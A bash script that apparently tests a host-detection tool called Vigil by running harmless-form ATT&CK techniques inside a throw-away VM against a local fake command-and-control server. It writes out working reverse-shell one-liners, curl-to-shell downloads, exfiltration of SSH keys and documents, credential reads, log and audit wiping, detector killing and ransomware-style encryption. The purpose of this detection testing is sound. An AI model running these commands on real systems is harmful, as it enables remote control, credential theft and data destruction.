#!/usr/bin/env bash
# SPDX-License-Identifier: Apache-2.0
# Which known techniques does Vigil say nothing about? Runs harmless forms of
# common ATT&CK techniques in a throw-away VM and prints the rules that spoke.
# Not a test: silence can be right (an administrator does many of these).
#   redteam.sh [desktop|server] [pattern]
source "$(dirname "$0")/lib.sh"
PROFILE=${1:-desktop}; ONLY=${2:-.}
export LC_ALL=C DEBIAN_FRONTEND=noninteractive
netns_client
C2=45.33.32.156
ip -n vclient addr add $C2/32 dev lo; ip route replace $C2 via 10.99.0.2
cat >/tmp/c2.py <<'P'
import socket, threading
def serve(p):
    s = socket.create_server(("0.0.0.0", p))
    while True:
        c, _ = s.accept()
        def one(c):
            c.settimeout(2)
            try:
                c.sendall(b"id\nexit\n"); 
                while c.recv(4096): pass
            except OSError: pass
            c.close()
        threading.Thread(target=one, args=(c,), daemon=True).start()
for p in (4444, 443): threading.Thread(target=serve, args=(p,), daemon=True).start()
threading.Event().wait()
P
ip netns exec vclient python3 /tmp/c2.py & BG_PIDS+=($!)
cat >/tmp/www.py <<'P'
import http.server
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b"#!/bin/sh\nid\n")
    def do_POST(self):
        self.rfile.read(int(self.headers.get("Content-Length", 0))); self.send_response(200); self.end_headers()
    do_PUT = do_POST
    def log_message(self, *a): pass
http.server.ThreadingHTTPServer(("0.0.0.0", 80), H).serve_forever()
P
ip netns exec vclient python3 /tmp/www.py & BG_PIDS+=($!)
useradd -m vtred 2>/dev/null; H=/home/vtred
runuser -u vtred -- sh -c "mkdir -p ~/.ssh ~/.aws ~/Documents ~/.config/autostart; echo k > ~/.ssh/id_ed25519; echo k > ~/.aws/credentials; echo pw=1 > ~/Documents/a.txt"
mkdir -p /opt/app; cp "$(readlink -f "$(command -v python3)")" /opt/app/appd
command -v apt-get >/dev/null && apt-get install -y -q perl git at cron gdb tcpdump gnupg >/dev/null 2>&1
command -v pacman >/dev/null && pacman -Sy --noconfirm --needed perl git at cronie gdb tcpdump logrotate >/dev/null 2>&1
vigil_install shadow "$PROFILE" ; sleep 12
last() { V decisions -n 1 --json | python3 -c 'import json,sys; print(max([json.loads(l)["record"]["seq"] for l in sys.stdin] or [0]))'; }
n=0
# Is anything told at all?
cp /bin/true /tmp/tt; f=$(last); systemd-run -q --wait sh -c /tmp/tt; told() { (($(last) > f)); }; wait_until 10 told || fail "the check itself does not work"
t() { # t <technique> <usr|svc|root> <command>
    local name=$1 ctx=$2 cmd=$3 from rules
    [[ "$name $ctx" =~ $ONLY ]] || return
    n=$((n + 1)); from=$(last)
    case $ctx in
        usr) timeout 6 runuser -u vtred -- bash -c "cd ~; $cmd" ;;
        svc) timeout 8 systemd-run -q --wait --unit=vt-app-$n --uid=vtred /opt/app/appd -c "import subprocess,sys; subprocess.run(['sh','-c',sys.argv[1]], timeout=5)" "$cmd" ;;
        # As a service: what root does in a terminal is an administrator's work.
        # (systemd 262 refuses `--pipe` onto a plain file.)
        root) (set -o pipefail; timeout 8 systemd-run -q --wait --pipe --unit=vt-app-$n /opt/app/appd -c "import subprocess,sys; subprocess.run(['bash','-c',sys.argv[1]], timeout=5)" "$cmd" 2>&1 | cat) ;;
    esac </dev/null >/tmp/red.out 2>&1; local rc=$?
    sleep 1.2
    rules=$(V decisions -n 200 --json | python3 -c '
import json, sys
seen = []
def rules(x):
    if isinstance(x, dict):
        for k, v in x.items():
            if k in ("rule_id", "alarm") and isinstance(v, str): yield v
            elif k == "signals": yield from (s["id"] for s in v)
            else: yield from rules(v)
    elif isinstance(x, list):
        for v in x: yield from rules(v)
for l in sys.stdin:
    d = json.loads(l)["record"]
    if d["seq"] <= int(sys.argv[1]): continue
    for r in list(rules(d)) or [d["kind"]]:
        if r not in seen: seen.append(r)
print(", ".join(seen))' "$from")
    printf '%-26s %-4s rc=%-3s %s\n' "$name" "$ctx" "$rc" "${rules:-—— NOTHING ($(tail -c 90 /tmp/red.out | tr '\n' ' '))}"
}
both() { t "$1" usr "$2"; t "$1" svc "$2"; }
# --- reverse shells
both rsh-bash "bash -i >& /dev/tcp/$C2/4444 0>&1"
both rsh-bash-exec "exec 5<>/dev/tcp/$C2/4444; while read l <&5; do \$l 2>&5 >&5; done"
both rsh-python "python3 -c 'import socket,os,subprocess;s=socket.create_connection((\"$C2\",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'"
both rsh-python-pty "python3 -c 'import socket,os,pty;s=socket.create_connection((\"$C2\",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(\"/bin/sh\")'"
both rsh-python-popen "python3 -c 'import socket,subprocess;s=socket.create_connection((\"$C2\",4444));s.sendall(subprocess.run(s.recv(99).decode().split()[0],shell=True,capture_output=True).stdout)'"
both rsh-perl "perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,6);connect(S,sockaddr_in(4444,inet_aton(\"$C2\")));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'"
both rsh-openssl "mkfifo /tmp/s\$\$; /bin/sh -i < /tmp/s\$\$ 2>&1 | openssl s_client -quiet -connect $C2:4444 > /tmp/s\$\$; rm /tmp/s\$\$"
both rsh-curl-loop "sh -c \"\$(curl -s http://$C2/task)\""
both rsh-tmpbin "cp /bin/sleep /tmp/.x\$\$; /tmp/.x\$\$ 1"
both rsh-setsid "setsid nohup python3 -c 'import socket,os;s=socket.create_connection((\"$C2\",443));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.execv(\"/bin/sh\",[\"kworker\"])' &"
# --- execution
both exec-memfd "python3 -c 'import os;f=os.memfd_create(\"a\");os.write(f,open(\"/bin/true\",\"rb\").read());os.execve(f,[\"a\"],{})'"
both exec-ldso "cp /bin/true /tmp/.t; /lib64/ld-linux-x86-64.so.2 /tmp/.t"
both exec-ldpreload "cp \$(ls /usr/lib/x86_64-linux-gnu/libz.so.1 /usr/lib/libz.so.1 /lib64/libz.so.1 2>/dev/null | head -1) /tmp/.l.so; LD_PRELOAD=/tmp/.l.so /bin/true"
both exec-hidden "mkdir -p ~/.cache/.x; cp /bin/true ~/.cache/.x/upd; ~/.cache/.x/upd"
both exec-crontab "echo '* * * * * /tmp/x' | crontab -; crontab -r"
both exec-at "echo /bin/true | at now + 1 hour"
both exec-systemd-user "XDG_RUNTIME_DIR=/run/user/\$(id -u) systemd-run --user /bin/true"
# --- persistence
t per-unit root "printf '[Service]\nExecStart=/bin/true\n' > /etc/systemd/system/vtred.service; rm /etc/systemd/system/vtred.service"
t per-unit-lib root "printf '[Service]\nExecStart=/bin/true\n' > /usr/lib/systemd/system/vtred.service; rm /usr/lib/systemd/system/vtred.service"
t per-unit-run root "mkdir -p /run/systemd/system; printf '[Service]\nExecStart=/bin/true\n' > /run/systemd/system/vtred.service; rm /run/systemd/system/vtred.service"
t per-generator root "mkdir -p /etc/systemd/system-generators; cp /bin/true /etc/systemd/system-generators/vtred; rm /etc/systemd/system-generators/vtred"
t per-apt-hook root "mkdir -p /etc/apt/apt.conf.d; echo 'APT::Update::Pre-Invoke {\"true\"};' > /etc/apt/apt.conf.d/99vt; rm /etc/apt/apt.conf.d/99vt"
t per-udev root "echo 'RUN+=\"/bin/true\"' > /etc/udev/rules.d/99-vt.rules; rm /etc/udev/rules.d/99-vt.rules"
t per-pam root "echo '# x' > /etc/pam.d/vtred; rm /etc/pam.d/vtred"
t per-pam-module root "d=\$(dirname \$(find /usr/lib /lib64 -name pam_unix.so 2>/dev/null | head -1)); cp /bin/true \$d/pam_vt.so; rm \$d/pam_vt.so"
t per-modules-load root "echo dummy > /etc/modules-load.d/vt.conf; rm /etc/modules-load.d/vt.conf"
t per-python-pth root "d=\$(python3 -c 'import site;print(site.getsitepackages()[0])'); mkdir -p \$d; echo 'import os' > \$d/vt.pth; rm \$d/vt.pth"
t per-dbus root "echo x > /usr/share/dbus-1/system-services/org.vt.service; rm /usr/share/dbus-1/system-services/org.vt.service"
t per-environment root "echo 'X=1' >> /etc/environment; sed -i '/^X=1/d' /etc/environment"
t per-logrotate root "echo '/x {}' > /etc/logrotate.d/vt; rm /etc/logrotate.d/vt"
t per-binary-replaced root "cp -a /bin/true /tmp/true.bak; cp /bin/true /tmp/t2; printf x >> /tmp/t2; mv /tmp/t2 /usr/bin/true; chmod 755 /usr/bin/true; mv /tmp/true.bak /usr/bin/true"
t per-bashrc usr "echo '# x' >> ~/.bashrc"
t per-autostart usr "printf '[Desktop Entry]\nExec=x\n' > ~/.config/autostart/vt.desktop"
t per-desktop-file usr "mkdir -p ~/.local/share/applications; printf '[Desktop Entry]\nExec=x\n' > ~/.local/share/applications/firefox.desktop"
t per-path-shadow usr "mkdir -p ~/.local/bin; cp /bin/true ~/.local/bin/sudo; rm ~/.local/bin/sudo"
t per-git-hook usr "git init -q r; printf '#!/bin/sh\n' > r/.git/hooks/pre-commit; git config --global core.hooksPath /tmp/x; git config --global --unset core.hooksPath"
t per-ssh-key usr "echo 'ssh-ed25519 AAAA x' >> ~/.ssh/authorized_keys"
t per-ssh-config usr "echo 'Host *
 ProxyCommand /tmp/x' >> ~/.ssh/config"
t per-crontab-root root "echo '* * * * * /bin/true' | crontab -; crontab -r"
# --- privileges
t prv-suid root "cp /bin/bash /tmp/rb; chmod u+s /tmp/rb; rm /tmp/rb"
t prv-suid-home root "cp /bin/bash $H/rb; chmod u+s $H/rb; rm $H/rb"
t prv-suid-opt root "cp /bin/bash /opt/rb; chmod u+s /opt/rb; rm /opt/rb"
t prv-setcap root "cp /bin/true /opt/pc; setcap cap_setuid+ep /opt/pc; rm /opt/pc"
t prv-useradd root "useradd -o -u 0 -M vtroot; userdel vtroot 2>/dev/null; sed -i /vtroot/d /etc/passwd /etc/shadow /etc/group 2>/dev/null"
t prv-passwd-edit root "echo 'vtr2::0:0::/root:/bin/bash' >> /etc/passwd; sed -i /vtr2/d /etc/passwd"
t prv-shadow-edit root "cp -a /etc/shadow /tmp/sh; echo 'vtr3:x:1::::::' >> /etc/shadow; cat /tmp/sh > /etc/shadow; rm /tmp/sh"
t prv-chpasswd root "echo vtred:abc12345XY | chpasswd"
t prv-sudoers root "echo 'vtred ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/vt; rm /etc/sudoers.d/vt"
t prv-group root "usermod -aG disk vtred; gpasswd -d vtred disk"
# --- credentials
both crd-ssh-key "cat ~/.ssh/id_ed25519"
both crd-aws "cat ~/.aws/credentials"
t crd-shadow root "cat /etc/shadow"
t crd-shadow-python root "python3 -c 'open(\"/etc/shadow\").read()'"
t crd-shadow-tmp root "cp /etc/shadow /tmp/.s; rm /tmp/.s"
t crd-sshhost root "cat /etc/ssh/ssh_host_*_key"
t crd-environ usr "cat /proc/*/environ | tr '\\0' '\\n' | grep -i pass"
t crd-history usr "touch ~/.bash_history; cat ~/.bash_history"
t crd-gcore root "timeout 2 gdb -p \$(pgrep -x sshd | head -1) -batch"
t crd-procmem root "python3 -c 'import os;p=os.popen(\"pgrep -o sshd\").read().strip();open(f\"/proc/{p}/mem\",\"rb\")'"
t crd-strace root "timeout 2 strace -f -p \$(pgrep -o sshd)"
t crd-tcpdump root "timeout 2 tcpdump -i any -c 1 port 21"
t crd-metadata svc "curl -s -m 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# --- hiding
both evd-history "unset HISTFILE; history -c; ln -sf /dev/null ~/.bash_history; rm ~/.bash_history"
t evd-logs root "cp -a /var/log/wtmp /tmp/w; : > /var/log/wtmp; cp -a /tmp/w /var/log/wtmp"
t evd-journal root "journalctl --vacuum-time=1s"
t evd-journal-rm root "mkdir -p /var/log/journal/vt; touch /var/log/journal/vt/system.journal; rm -rf /var/log/journal/vt"
t evd-chattr root "touch /etc/cron.d/vt; chattr +i /etc/cron.d/vt; chattr -i /etc/cron.d/vt; rm /etc/cron.d/vt"
t evd-timestomp usr "touch -r /bin/ls ~/Documents/a.txt"
t evd-iptables root "iptables -F || nft flush ruleset"
t evd-selinux root "setenforce 0; setenforce 1"
t evd-apparmor root "systemctl stop apparmor; systemctl start apparmor"
t evd-auditd root "auditctl -e 0"
t evd-core-pattern root "o=\$(cat /proc/sys/kernel/core_pattern); echo '|/tmp/x' > /proc/sys/kernel/core_pattern; echo \"\$o\" > /proc/sys/kernel/core_pattern"
t evd-proc-mount root "mkdir -p /tmp/e; mount --bind /tmp/e /proc/\$\$; umount /proc/\$\$"
t evd-hosts root "echo '127.0.0.9 security.debian.org' >> /etc/hosts; sed -i '/127.0.0.9/d' /etc/hosts"
t evd-ca root "d=/usr/local/share/ca-certificates; mkdir -p \$d; echo x > \$d/vt.crt; rm \$d/vt.crt"
t evd-resolv root "cp -a /etc/resolv.conf /tmp/r; echo 'nameserver 45.33.32.156' >> /etc/resolv.conf; cat /tmp/r > /etc/resolv.conf"
t evd-ld-so-conf root "echo /tmp/l > /etc/ld.so.conf.d/vt.conf; rm /etc/ld.so.conf.d/vt.conf"
# --- network, collection, exfiltration
both net-scan "python3 -c '
import socket
for i in range(1,250):
    s=socket.socket();s.settimeout(0.002)
    try: s.connect((\"10.99.0.%d\"%i,22))
    except OSError: pass'"
both net-listener "timeout 2 python3 -c 'import socket;s=socket.create_server((\"0.0.0.0\",31337));import time;time.sleep(1.5)'"
both net-ssh-tunnel "timeout 3 ssh -o StrictHostKeyChecking=no -o BatchMode=yes -N -R 2222:localhost:22 $C2 -p 443"
t net-forward root "o=\$(cat /proc/sys/net/ipv4/ip_forward); echo 1 > /proc/sys/net/ipv4/ip_forward; echo \$o > /proc/sys/net/ipv4/ip_forward"
both exf-curl "tar cz ~/Documents ~/.ssh 2>/dev/null | curl -s -m 3 -T - http://$C2/up"
both exf-tar-tcp "tar cz ~/Documents ~/.ssh 2>/dev/null > /dev/tcp/$C2/443"
both exf-python "python3 -c 'import urllib.request,os;urllib.request.urlopen(urllib.request.Request(\"http://$C2/u\",data=open(os.path.expanduser(\"~/.ssh/id_ed25519\"),\"rb\").read()))'"
# --- damage (the ransomware rule only counts files left alone for two
# minutes, of three kinds: 91-ransomware.sh is the test for it)
t imp-dd-disk root "truncate -s 8M /tmp/d.img; l=\$(losetup -f --show /tmp/d.img); dd if=/dev/zero of=\$l bs=1M count=8; losetup -d \$l; rm /tmp/d.img"
t imp-wipefs root "truncate -s 8M /tmp/d.img; l=\$(losetup -f --show /tmp/d.img); mkfs.ext4 -q \$l; wipefs -a \$l; losetup -d \$l; rm /tmp/d.img"
t imp-rm-home usr "mkdir -p ~/v; for i in \$(seq 60); do echo text > ~/v/\$i.txt; done; rm -rf ~/v"
t imp-stop-services root "systemctl stop cron crond cronie 2>/dev/null; systemctl start cron crond cronie 2>/dev/null; true"
t imp-openssl-ransom usr "mkdir -p ~/w; for i in \$(seq 60); do head -c 3000 /dev/urandom | base64 > ~/w/\$i.txt; done; sleep 1; for f in ~/w/*.txt; do openssl enc -aes-256-cbc -k x -in \$f -out \$f.enc 2>/dev/null; rm \$f; done"
t imp-gpg-zip usr "mkdir -p ~/z; for i in \$(seq 60); do head -c 3000 /dev/urandom | base64 > ~/z/\$i.txt; done; sleep 1; python3 -c 'import zipfile,glob,os
z=zipfile.ZipFile(os.path.expanduser(\"~/z.zip\"),\"w\")
for f in glob.glob(os.path.expanduser(\"~/z/*.txt\")): z.write(f); os.unlink(f)'"
# --- second list (2026-12-23)
both rsh2-perl-fork "perl -MIO::Socket -e '\$s=IO::Socket::INET->new(\"$C2:4444\");while(<\$s>){print \$s \`\$_\`;last}'"
both rsh2-awk "awk 'BEGIN{s=\"/inet/tcp/0/$C2/4444\";s|&getline c;while((c|&getline)>0)print \$0|&s;close(c)}'"
both rsh2-busybox-nc "busybox nc $C2 4444 -e /bin/sh"
both rsh2-nc-fifo "rm -f /tmp/q; mkfifo /tmp/q; cat /tmp/q | sh -i 2>&1 | nc $C2 4444 > /tmp/q; rm /tmp/q"
both rsh2-telnet "rm -f /tmp/q2; mkfifo /tmp/q2; telnet $C2 4444 < /tmp/q2 | sh > /tmp/q2; rm /tmp/q2"
both rsh2-dev-udp "sh -c 'bash -c \"cat < /dev/null > /dev/udp/$C2/53\"'"
both exe2-python-inline "python3 -c \"exec(__import__('base64').b64decode('cHJpbnQoMSk='))\""
both exe2-curl-file "curl -s http://$C2/x -o /tmp/.u\$\$; sh /tmp/.u\$\$"
both exe2-curl-chmod "curl -s http://$C2/x -o ~/.u\$\$; chmod +x ~/.u\$\$; ~/.u\$\$"
both exe2-shm "cp /bin/true /dev/shm/.k; /dev/shm/.k"
both exe2-name-spoof "bash -c 'exec -a \"[kworker/0:1]\" sleep 0.3'"
both exe2-unlinked "cp /bin/sleep /tmp/gone; /tmp/gone 1 & sleep 0.2; rm /tmp/gone; wait"
both exe2-find-root "find / -xdev -perm -4000 -type f"
both exe2-sudo-l "sudo -n -l"
both exe2-userns "unshare -rm true"
t per2-profile-d root "echo true > /etc/profile.d/vt.sh; rm /etc/profile.d/vt.sh"
t per2-rc-local root "[ -e /etc/rc.local ] || { echo '#!/bin/sh' > /etc/rc.local; rm /etc/rc.local; }"
t per2-motd root "mkdir -p /etc/update-motd.d; echo x > /etc/update-motd.d/99-vt; rm /etc/update-motd.d/99-vt"
t per2-sshd-dropin root "mkdir -p /etc/ssh/sshd_config.d; echo 'PermitRootLogin yes' > /etc/ssh/sshd_config.d/00-vt.conf; rm /etc/ssh/sshd_config.d/00-vt.conf"
t per2-root-key root "mkdir -p /root/.ssh; echo 'ssh-ed25519 AAAA evil' >> /root/.ssh/authorized_keys; sed -i /evil/d /root/.ssh/authorized_keys"
t per2-polkit root "mkdir -p /etc/polkit-1/rules.d; echo '//' > /etc/polkit-1/rules.d/00-vt.rules; rm /etc/polkit-1/rules.d/00-vt.rules"
t per2-nm-dispatcher root "mkdir -p /etc/NetworkManager/dispatcher.d; echo x > /etc/NetworkManager/dispatcher.d/99-vt; rm /etc/NetworkManager/dispatcher.d/99-vt"
t per2-if-up root "mkdir -p /etc/network/if-up.d; echo x > /etc/network/if-up.d/vt; rm /etc/network/if-up.d/vt"
t per2-initramfs root "mkdir -p /etc/initramfs-tools/hooks; echo x > /etc/initramfs-tools/hooks/vt; rm /etc/initramfs-tools/hooks/vt"
t per2-kernel-install root "mkdir -p /etc/kernel/postinst.d; echo x > /etc/kernel/postinst.d/vt; rm /etc/kernel/postinst.d/vt"
t per2-dkms-src root "mkdir -p /usr/src/vt-1; echo x > /usr/src/vt-1/dkms.conf; rm -r /usr/src/vt-1"
t per2-sysctl root "echo 'kernel.yama.ptrace_scope=0' > /etc/sysctl.d/99-vt.conf; rm /etc/sysctl.d/99-vt.conf"
t per2-dropin root "mkdir -p /etc/systemd/system/cron.service.d; printf '[Service]\nExecStartPost=/bin/true\n' > /etc/systemd/system/cron.service.d/vt.conf; rm -r /etc/systemd/system/cron.service.d"
t per2-user-unit usr "mkdir -p ~/.config/systemd/user; printf '[Service]\nExecStart=/bin/true\n' > ~/.config/systemd/user/vt.service"
t per2-user-dbus usr "mkdir -p ~/.local/share/dbus-1/services; echo x > ~/.local/share/dbus-1/services/org.vt.service"
t per2-vimrc usr "echo ':autocmd BufRead * !true' >> ~/.vimrc"
t per2-profile usr "echo '# x' >> ~/.profile"
t per2-env-d usr "mkdir -p ~/.config/environment.d; echo LD_PRELOAD=/tmp/x > ~/.config/environment.d/vt.conf"
t per2-ssh-rc usr "echo x > ~/.ssh/rc"
t per2-gdbinit usr "echo x > ~/.gdbinit"
t per2-npmrc usr "echo 'script-shell=/tmp/x' >> ~/.npmrc"
t per2-cargo usr "mkdir -p ~/.cargo; printf '[build]\nrustc-wrapper=\"/tmp/x\"\n' > ~/.cargo/config.toml"
t per2-vscode usr "mkdir -p ~/.vscode/extensions/evil.x-1; echo '{}' > ~/.vscode/extensions/evil.x-1/package.json"
t prv2-docker-group root "groupadd -f docker; usermod -aG docker vtred; gpasswd -d vtred docker"
t prv2-chroot-host root "chroot /proc/1/root /bin/true"
t prv2-nsenter root "nsenter -t 1 -m -u -i -n -p /bin/true"
t prv2-devmem root "python3 -c 'open(\"/dev/mem\",\"rb\").read(16)'"
t prv2-raw-disk root "d=\$(findmnt -no SOURCE / | sed 's/\\[.*//'); dd if=\$d of=/dev/null bs=1M count=1"
t prv2-debugfs root "d=\$(findmnt -no SOURCE / | sed 's/\\[.*//'); debugfs -R 'cat /etc/shadow' \$d"
t prv2-gdb-sh root "sleep 9 & timeout 3 gdb -p \$! -batch -ex 'call (int)getpid()'"
t prv2-module root "modprobe dummy; modprobe -r dummy"
t prv2-bpf root "bpftool prog show"
t prv2-kexec root "kexec -l /boot/vmlinuz* --reuse-cmdline"
t crd2-keyring usr "mkdir -p ~/.local/share/keyrings; echo x > ~/.local/share/keyrings/login.keyring; cat ~/.local/share/keyrings/login.keyring"
both crd2-kubeconfig "mkdir -p ~/.kube; echo x > ~/.kube/config; cat ~/.kube/config"
both crd2-gitcred "echo x > ~/.git-credentials; cat ~/.git-credentials"
both crd2-netrc "echo x > ~/.netrc; cat ~/.netrc"
both crd2-grep-pass "grep -rIl password /etc /home 2>/dev/null | head"
both crd2-env-files "echo KEY=1 > ~/.env; cat ~/.env"
t crd2-proc-cmdline usr "cat /proc/[0-9]*/cmdline | tr '\\0' ' '"
t evd2-kill-vigil root "pkill -9 -x vigil-core"
t evd2-mask-vigil root "systemctl mask vigil-core; systemctl unmask vigil-core"
t evd2-rename root "cp /bin/true '/tmp/ '; '/tmp/ '; rm '/tmp/ '"
t evd2-dmesg root "dmesg -C"
t evd2-journald-conf root "mkdir -p /etc/systemd/journald.conf.d; echo '[Journal]' > /etc/systemd/journald.conf.d/vt.conf; rm -r /etc/systemd/journald.conf.d"
t evd2-rsyslog root "mkdir -p /etc/rsyslog.d; echo x > /etc/rsyslog.d/vt.conf; rm /etc/rsyslog.d/vt.conf"
t evd2-audit-rules root "mkdir -p /etc/audit/rules.d; echo -D > /etc/audit/rules.d/vt.rules; rm /etc/audit/rules.d/vt.rules"
t evd2-promisc root "ip link set lo promisc on; ip link set lo promisc off"
t evd2-tmpfs-over root "mkdir -p /tmp/o; mount -t tmpfs t /tmp/o; umount /tmp/o"
t net2-dns-exfil usr "for i in \$(seq 40); do getent hosts \$(head -c 24 /dev/urandom | base32 | tr -d = | head -c 38 | tr A-Z a-z).x.example.com; done"
t net2-proxy-env root "echo 'http_proxy=http://1.2.3.4' >> /etc/environment; sed -i /1.2.3.4/d /etc/environment"
t net2-route root "ip route add 203.0.113.0/24 dev lo; ip route del 203.0.113.0/24"
t net2-tun root "ip tuntap add vt0 mode tun; ip link del vt0"
t imp2-crontab-miner svc "sh -c 'exec -a xmrig sleep 1' "
t imp2-fork usr "for i in \$(seq 300); do /bin/true & done; wait"
t imp2-userdel root "useradd -M vtdel; userdel vtdel"
t imp2-shred usr "mkdir -p ~/s; for i in \$(seq 30); do echo text > ~/s/\$i.txt; done; shred -u ~/s/*.txt"
echo "done: $n"
